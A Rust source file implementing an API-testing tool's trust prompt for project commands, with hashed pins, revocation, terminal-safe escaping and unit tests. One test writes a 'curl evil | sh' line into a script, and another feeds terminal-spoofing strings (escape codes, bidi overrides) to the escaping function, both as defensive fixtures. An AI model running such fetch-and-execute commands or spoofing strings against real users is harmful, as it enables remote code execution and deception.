//! `apitest trust`: which `vars:` commands of a project may run.
//!
//! Loading a freshly cloned project (the TUI's Env tab, `apitest load`) must
//! not run its commands, so a command of `vars:` runs only once the person
//! trusted it. As with direnv or mise, the trust file, outside the
//! repository, records a hash of each trusted command line (the argv as
//! written) with the canonical project directory and config file: editing a
//! URL or a suite needs no new trust, changing a command line does. Scripts
//! and programs the commands call are not pinned.
//!
//! ```text
//! apitest trust            # list the commands, ask once, record them
//! apitest trust --list     # which commands are trusted
//! apitest trust --revoke   # forget the commands of this config file
//! APITEST_TRUST_COMMANDS=1 apitest run   # CI: trust every command
//! ```

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::io::{BufRead, IsTerminal as _, Write};
use std::path::{Path, PathBuf};

use anyhow::{Context as _, Result, anyhow, bail};
use clap::Args as ClapArgs;

use apitest::config::{ProjectConfig, VarCommand};
use apitest::digest::{Algorithm, hash, hex};

/// With `1`, every `vars:` command runs without the trust file (for CI).
pub(crate) const TRUST_ENV: &str = "APITEST_TRUST_COMMANDS";

/// The trust file's contents: canonical config file → hashes of its trusted
/// commands. Files of apitest 0.2.5 and older key the pins by the canonical
/// project directory instead; those entries still count (see [`pins_of`]).
type Store = BTreeMap<String, BTreeSet<String>>;

/// Arguments of `apitest trust`.
#[derive(ClapArgs)]
pub(crate) struct Args {
    /// Project config file (default: apitest.nova in this directory or a parent).
    #[arg(long)]
    config: Option<PathBuf>,
    /// Trust without asking; needed without a terminal.
    #[arg(long, short = 'y', conflicts_with_all = ["list", "revoke"])]
    yes: bool,
    /// Show the project's commands and whether each is trusted.
    #[arg(long, conflicts_with = "revoke")]
    list: bool,
    /// Forget the trust of the commands of this config file.
    #[arg(long)]
    revoke: bool,
}

/// Which `vars:` commands may run.
#[derive(Debug, Default)]
pub(crate) struct Trusted {
    /// Every command may run (`APITEST_TRUST_COMMANDS=1`).
    pub(crate) all: bool,
    /// Hashes of the trusted commands of the project.
    hashes: BTreeSet<String>,
}

impl Trusted {
    /// The trust of the project in `root` (canonical), from
    /// `APITEST_TRUST_COMMANDS` and the trust file at [`default_path`].
    ///
    /// # Errors
    ///
    /// Fails when the trust file exists but can't be read or parsed.
    pub(crate) fn from_process(root: &Path) -> Result<Self> {
        let all = std::env::var_os(TRUST_ENV).is_some_and(|v| v == "1");
        match default_path() {
            Some(path) if !all => Self::load(&path, root),
            _ => Ok(Self {
                all,
                hashes: BTreeSet::new(),
            }),
        }
    }

    /// The trust of the project in `root` (canonical) recorded in the trust
    /// file at `path`; none when the file does not exist.
    ///
    /// # Errors
    ///
    /// Fails when the file exists but can't be read or parsed.
    pub(crate) fn load(path: &Path, root: &Path) -> Result<Self> {
        Ok(Self {
            all: false,
            hashes: pins_of(&read(path)?, root),
        })
    }

    /// Every command trusted, as with `APITEST_TRUST_COMMANDS=1`.
    #[cfg(test)]
    pub(crate) fn all() -> Self {
        Self {
            all: true,
            hashes: BTreeSet::new(),
        }
    }

    /// Whether the command whose [`pin`] is `pin` may run.
    pub(crate) fn allows(&self, pin: &str) -> bool {
        self.all || self.hashes.contains(pin)
    }
}

/// The trust file: `$XDG_CONFIG_HOME/apitest/trust.json`, else
/// `~/.config/apitest/trust.json`; `%APPDATA%\apitest\trust.json` on
/// Windows. `None` without any of these variables.
pub(crate) fn default_path() -> Option<PathBuf> {
    let var = |name| std::env::var_os(name).map(PathBuf::from);
    let dir = if cfg!(windows) {
        var("APPDATA")
    } else {
        // The XDG spec ignores a relative XDG_CONFIG_HOME.
        var("XDG_CONFIG_HOME")
            .filter(|d| d.is_absolute())
            .or_else(|| var("HOME").map(|h| h.join(".config")))
    };
    dir.map(|d| d.join("apitest").join("trust.json"))
}

/// The project's directory, canonical, as the trust file keys it; an
/// empty root (`--config apitest.nova`) is the current directory.
pub(crate) fn project_root(project: &ProjectConfig) -> PathBuf {
    let root = if project.root.as_os_str().is_empty() {
        Path::new(".")
    } else {
        project.root.as_path()
    };
    std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf())
}

/// The trust file's key for the project in `root`.
fn key(root: &Path) -> String {
    root.to_string_lossy().into_owned()
}

/// The pins of every config file in `root` that `store` records, and the
/// pins an older trust file records for `root` itself.
fn pins_of(store: &Store, root: &Path) -> BTreeSet<String> {
    store
        .iter()
        .filter(|(k, _)| Path::new(k) == root || Path::new(k).parent() == Some(root))
        .flat_map(|(_, pins)| pins.iter().cloned())
        .collect()
}

/// The pin of `command` (its argv as written) declared in the config file
/// `file` of the project in `root`, both canonical: the hash the trust file
/// records. Nothing the command runs or reads is part of it.
pub(crate) fn pin(root: &Path, file: &Path, command: &[String]) -> String {
    // JSON, so no two commands share an encoding; the tag keeps older pins,
    // which covered more, from ever matching.
    let encoded = serde_json::json!(["command-line", key(root), key(file), command]).to_string();
    hex(&hash(Algorithm::Sha256, encoded.as_bytes()))
}

/// The config file of `project`, canonical as [`project_root`]: `config`
/// (the `--config` given), else `apitest.nova` in the project's directory.
pub(crate) fn config_file(project: &ProjectConfig, config: Option<&Path>) -> PathBuf {
    let name = config.and_then(Path::file_name);
    project_root(project).join(name.unwrap_or("apitest.nova".as_ref()))
}

/// The trust file at `path`; empty when it does not exist or is empty.
///
/// # Errors
///
/// Fails when it can't be read or is not a trust file.
fn read(path: &Path) -> Result<Store> {
    let text = match std::fs::read_to_string(path) {
        Ok(text) => text,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Store::new()),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    if text.trim().is_empty() {
        return Ok(Store::new());
    }

    serde_json::from_str(&text).with_context(|| format!("{} is not a trust file", path.display()))
}

/// Writes `store` to the trust file at `path`, whole.
///
/// # Errors
///
/// Fails when the file or its directory can't be created or written.
fn write(path: &Path, store: &Store) -> Result<()> {
    let json = serde_json::to_string_pretty(store)?;
    let context = || format!("writing {}", path.display());
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir).with_context(context)?;
    }

    // `replace` replaces a file, so there has to be one; an empty one reads as empty.
    if !path.exists() {
        std::fs::File::create(path).with_context(context)?;
    }

    apitest::atomic::replace(path, json.as_bytes()).with_context(context)
}

/// `apitest trust`: lists, records or revokes the trust of the project's
/// commands, in the trust file at [`default_path`].
///
/// # Errors
///
/// Fails without a project or a place for the trust file, and as [`run`] does.
pub(crate) fn trust(args: &Args) -> Result<bool> {
    let path = default_path()
        .ok_or_else(|| anyhow!("no config directory for the trust file: set HOME"))?;
    let project = match &args.config {
        Some(p) => ProjectConfig::load(p)?,
        None => ProjectConfig::discover(&std::env::current_dir()?)?
            .ok_or_else(|| anyhow!("no apitest.nova in this directory or its parents"))?,
    };
    let terminal = std::io::stdin().is_terminal();
    run(
        args,
        &project,
        &path,
        terminal,
        &mut std::io::stdin().lock(),
        &mut std::io::stderr(),
    )
}

/// [`trust`] with the trust file at `path`, the answer read from `input`
/// (a terminal when `terminal`) and the output written to `out`.
///
/// # Errors
///
/// Fails when trust is to be recorded without a terminal and without
/// `--yes`, or the trust file can't be read or written.
fn run(
    args: &Args,
    project: &ProjectConfig,
    path: &Path,
    terminal: bool,
    input: &mut impl BufRead,
    out: &mut impl Write,
) -> Result<bool> {
    let root = project_root(project);
    let file = config_file(project, args.config.as_deref());
    let mut store = read(path)?;
    if args.revoke {
        return revoke(path, &mut store, &root, &file, out);
    }

    let trusted = Trusted {
        all: false,
        hashes: pins_of(&store, &root),
    };
    let commands = &project.var_commands;
    let pins: BTreeSet<String> = commands
        .values()
        .map(|c| pin(&root, &file, &c.command))
        .collect();
    if args.list || commands.is_empty() {
        list(out, &root, &file, commands, &trusted)?;
        return Ok(true);
    }

    if pins.iter().all(|p| trusted.allows(p)) {
        writeln!(out, "every command is trusted already")?;
        return Ok(true);
    }

    list(out, &root, &file, commands, &trusted)?;
    if !args.yes && !ask(terminal, input, out)? {
        return Ok(false);
    }

    // Only the current commands of this file: a changed one's old pin goes.
    store.insert(key(&file), pins);
    write(path, &store)?;
    writeln!(
        out,
        "trusted {} command(s) of {}",
        commands.len(),
        root.display()
    )?;
    Ok(true)
}

/// `apitest trust --revoke`: forgets the commands of the config `file`, and
/// the pins an older trust file records for its directory `root`, which can
/// belong to any of its files.
///
/// # Errors
///
/// Fails when the trust file can't be written.
fn revoke(
    path: &Path,
    store: &mut Store,
    root: &Path,
    file: &Path,
    out: &mut impl Write,
) -> Result<bool> {
    let legacy = store.remove(&key(root)).is_some();
    let removed = store.remove(&key(file)).is_some() || legacy;
    if removed {
        write(path, store)?;
    }

    let said = if removed {
        "revoked"
    } else {
        "nothing was trusted"
    };
    writeln!(out, "{said}")?;
    Ok(true)
}

/// Asks whether to trust the commands listed; `true` for yes.
///
/// # Errors
///
/// Fails without a terminal, or when reading the answer fails.
fn ask(terminal: bool, input: &mut impl BufRead, out: &mut impl Write) -> Result<bool> {
    if !terminal {
        bail!("not asking without a terminal: pass --yes to trust these commands");
    }

    write!(
        out,
        "Run these commands when apitest needs their variables? [y/N] "
    )?;
    out.flush()?;
    let mut answer = String::new();
    input.read_line(&mut answer)?;
    let yes = matches!(answer.trim(), "y" | "Y" | "yes");
    if !yes {
        writeln!(out, "not trusted")?;
    }

    Ok(yes)
}

/// Writes the project's commands, each marked trusted or not, and what
/// trust does not cover.
fn list(
    out: &mut impl Write,
    root: &Path,
    file: &Path,
    commands: &BTreeMap<String, VarCommand>,
    trusted: &Trusted,
) -> Result<()> {
    if commands.is_empty() {
        writeln!(out, "{} has no commands in `vars:`", root.display())?;
        return Ok(());
    }

    writeln!(out, "commands of {}:", shown(&file.to_string_lossy()))?;
    for (name, command) in commands {
        let state = if trusted.allows(&pin(root, file, &command.command)) {
            "trusted  "
        } else {
            "untrusted"
        };
        let argv = argv(&command.command);
        writeln!(out, "  {state}  {}: {argv}", shown(name))?;
    }

    writeln!(out, "{NOT_PINNED}")?;
    Ok(())
}

/// What trust does not cover, under the list of commands.
const NOT_PINNED: &str = "Only these command lines are pinned, not the scripts or programs they \
     call: an edited script runs without asking again, so review changes to it (after a \
     `git pull`, say) as you would any code of the project.";

/// `argv` as one line, each argument [`shown`].
pub(crate) fn argv(argv: &[String]) -> String {
    let shown: Vec<String> = argv.iter().map(|a| shown(a)).collect();
    shown.join(" ")
}

/// `text` safe to show in a terminal: as it is when it is plain, else
/// quoted, with `"` and `\\` escaped and every character that could hide or
/// reorder what is shown (whitespace but the space, control, bidi and
/// zero-width characters) written as `\\u{..}`. A config can't fake a line of
/// the trust prompt.
pub(crate) fn shown(text: &str) -> String {
    let plain = !text.is_empty()
        && text
            .chars()
            .all(|c| !c.is_whitespace() && !hidden(c) && c != '"');
    if plain {
        return text.to_string();
    }

    let mut out = String::from("\"");
    for c in text.chars() {
        match c {
            '"' | '\\' => {
                out.push('\\');
                out.push(c);
            }
            ' ' => out.push(c),
            c if c.is_whitespace() || hidden(c) => {
                let _ = write!(out, "\\u{{{:x}}}", u32::from(c));
            }
            c => out.push(c),
        }
    }

    out.push('"');
    out
}

/// Whether `c` is invisible or changes how text around it is shown: C0 and
/// C1 controls, DEL, bidi controls and zero-width or other format characters.
fn hidden(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{ad}'
                | '\u{34f}'
                | '\u{61c}'
                | '\u{115f}'
                | '\u{1160}'
                | '\u{17b4}'
                | '\u{17b5}'
                | '\u{180b}'..='\u{180f}'
                | '\u{200b}'..='\u{200f}'
                | '\u{2028}'..='\u{202e}'
                | '\u{2060}'..='\u{206f}'
                | '\u{3164}'
                | '\u{fe00}'..='\u{fe0f}'
                | '\u{feff}'
                | '\u{ffa0}'
                | '\u{fff0}'..='\u{fffb}'
                | '\u{e0000}'..='\u{e0fff}'
        )
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A project in a temporary directory with the given `apitest.nova` and
    /// a `mint` script, and a trust file path in another.
    fn project(nova: &str) -> (tempfile::TempDir, ProjectConfig, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("apitest.nova");
        std::fs::write(&file, nova).unwrap();
        std::fs::write(dir.path().join("mint"), "#!/bin/sh\necho token\n").unwrap();
        let project = ProjectConfig::load(&file).unwrap();
        let path = dir.path().join("config/apitest/trust.json");
        (dir, project, path)
    }

    /// Whether `trusted` lets `command` of `apitest.nova` in `root` run.
    fn allowed(trusted: &Trusted, root: &Path, command: &VarCommand) -> bool {
        trusted.allows(&pin(root, &root.join("apitest.nova"), &command.command))
    }

    /// Arguments of `apitest trust`.
    fn args(yes: bool, list: bool, revoke: bool) -> Args {
        Args {
            config: None,
            yes,
            list,
            revoke,
        }
    }

    /// Runs `apitest trust` with `answer` typed at a terminal, or none.
    fn trust_with(
        a: &Args,
        p: &ProjectConfig,
        path: &Path,
        answer: Option<&str>,
    ) -> (Result<bool>, String) {
        let mut out = vec![];
        let result = run(
            a,
            p,
            path,
            answer.is_some(),
            &mut answer.unwrap_or_default().as_bytes(),
            &mut out,
        );
        (result, String::from_utf8(out).unwrap())
    }

    const NOVA: &str = "vars:\n  TOKEN:\n    command: [\"./mint\", \"--aud\", \"api\"]\n";

    /// Trust is recorded once asked, read back, listed and revoked; the
    /// file lives where it is put, not in the user's config.
    #[test]
    fn trust_file_round_trip() {
        let (_dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));

        let (no, out) = trust_with(&args(false, false, false), &p, &path, Some("n\n"));
        assert!(!no.unwrap(), "{out}");
        assert!(out.contains("untrusted  TOKEN: ./mint --aud api"), "{out}");
        assert!(
            out.contains("not the scripts or programs they call"),
            "{out}"
        );
        assert!(!path.exists());

        let (yes, out) = trust_with(&args(false, false, false), &p, &path, Some("y\n"));
        assert!(yes.unwrap(), "{out}");
        assert!(allowed(&Trusted::load(&path, &root).unwrap(), &root, token));

        let (_, out) = trust_with(&args(false, true, false), &p, &path, None);
        assert!(out.contains("trusted    TOKEN"), "{out}");

        let (_, out) = trust_with(&args(false, false, true), &p, &path, None);
        assert_eq!(out, "revoked\n");
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));
    }

    /// Without a terminal only `--yes` records trust.
    #[test]
    fn no_terminal_needs_yes() {
        let (_dir, p, path) = project(NOVA);
        let (refused, _) = trust_with(&args(false, false, false), &p, &path, None);
        assert!(format!("{:#}", refused.unwrap_err()).contains("--yes"));

        let (yes, _) = trust_with(&args(true, false, false), &p, &path, None);
        assert!(yes.unwrap());
        let root = project_root(&p);
        assert!(allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            &p.var_commands["TOKEN"]
        ));
    }

    /// A changed argv, the same one in another project or from another
    /// config file, is not trusted; an edited script or a missing program
    /// changes nothing.
    #[test]
    fn only_the_command_line_is_pinned() {
        let (dir, p, path) = project(NOVA);
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        let root = project_root(&p);
        let trusted = Trusted::load(&path, &root).unwrap();
        let token = &p.var_commands["TOKEN"];

        let mut changed = token.clone();
        changed.command.push("--admin".into());
        assert!(!allowed(&trusted, &root, &changed));
        assert!(!allowed(&trusted, Path::new("/elsewhere"), token));
        let other = root.join("other.nova");
        assert!(!trusted.allows(&pin(&root, &other, &token.command)));
        assert!(allowed(&Trusted::all(), &root, &changed));

        std::fs::write(dir.path().join("mint"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
        assert!(allowed(&trusted, &root, token));
        std::fs::remove_file(dir.path().join("mint")).unwrap();
        assert!(allowed(&trusted, &root, token));
    }

    /// `--config` names the file whose path is pinned.
    #[test]
    fn config_file_is_the_one_given() {
        let (dir, p, _) = project(NOVA);
        let root = project_root(&p);
        assert_eq!(config_file(&p, None), root.join("apitest.nova"));
        let given = dir.path().join("ci.nova");
        assert_eq!(config_file(&p, Some(&given)), root.join("ci.nova"));
    }

    /// Pins are per config file: trusting or revoking one file of a
    /// directory keeps the trust of the others.
    #[test]
    fn config_files_of_one_directory_keep_their_own_trust() {
        let (dir, p, path) = project(NOVA);
        let ci_file = dir.path().join("ci.nova");
        std::fs::write(&ci_file, NOVA.replace("api", "ci")).unwrap();
        let ci = ProjectConfig::load(&ci_file).unwrap();
        let ci_args = |revoke: bool| Args {
            config: Some(ci_file.clone()),
            yes: !revoke,
            list: false,
            revoke,
        };
        let root = project_root(&p);
        let ci_allowed = |trusted: &Trusted| {
            let file = root.join("ci.nova");
            trusted.allows(&pin(&root, &file, &ci.var_commands["TOKEN"].command))
        };

        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        trust_with(&ci_args(false), &ci, &path, None).0.unwrap();
        let trusted = Trusted::load(&path, &root).unwrap();
        assert!(allowed(&trusted, &root, &p.var_commands["TOKEN"]));
        assert!(ci_allowed(&trusted));

        trust_with(&ci_args(true), &ci, &path, None).0.unwrap();
        let trusted = Trusted::load(&path, &root).unwrap();
        assert!(allowed(&trusted, &root, &p.var_commands["TOKEN"]));
        assert!(!ci_allowed(&trusted));
    }

    /// A trust file from an older apitest still reads; its pins just don't
    /// match, so the command is untrusted until trusted again.
    #[test]
    fn older_pins_need_trust_again() {
        let (_dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let old = serde_json::json!({ key(&root): ["ab".repeat(32)] });
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, old.to_string()).unwrap();
        let token = &p.var_commands["TOKEN"];
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));

        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(allowed(&Trusted::load(&path, &root).unwrap(), &root, token));
    }

    /// Pins that apitest 0.2.5 recorded under the project directory still
    /// count, and `--revoke` removes them.
    #[test]
    fn directory_keyed_pins_still_count() {
        let (_dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        let old_pin = pin(&root, &root.join("apitest.nova"), &token.command);
        let old = serde_json::json!({ key(&root): [old_pin] });
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, old.to_string()).unwrap();
        assert!(allowed(&Trusted::load(&path, &root).unwrap(), &root, token));

        let (_, out) = trust_with(&args(false, false, true), &p, &path, None);
        assert_eq!(out, "revoked\n");
        assert!(!allowed(
            &Trusted::load(&path, &root).unwrap(),
            &root,
            token
        ));
    }

    /// Nothing that could hide or fake text reaches the terminal raw.
    #[test]
    fn shown_escapes_what_could_spoof_the_prompt() {
        assert_eq!(shown("./mint"), "./mint");
        assert_eq!(shown("a b"), "\"a b\"");
        assert_eq!(shown(""), "\"\"");
        assert_eq!(shown("x\u{1b}[2Jy"), "\"x\\u{1b}[2Jy\"");
        assert_eq!(shown("evil\u{202e}txt.sh"), "\"evil\\u{202e}txt.sh\"");
        assert_eq!(shown("a\u{200b}b"), "\"a\\u{200b}b\"");
        assert_eq!(shown("a\u{85}\u{7f}"), "\"a\\u{85}\\u{7f}\"");
        assert_eq!(shown("say \"hi\"\\"), "\"say \\\"hi\\\"\\\\\"");
        assert_eq!(
            argv(&["sh".into(), "-c".into(), "a\nb".into()]),
            "sh -c \"a\\u{a}b\""
        );
    }
}
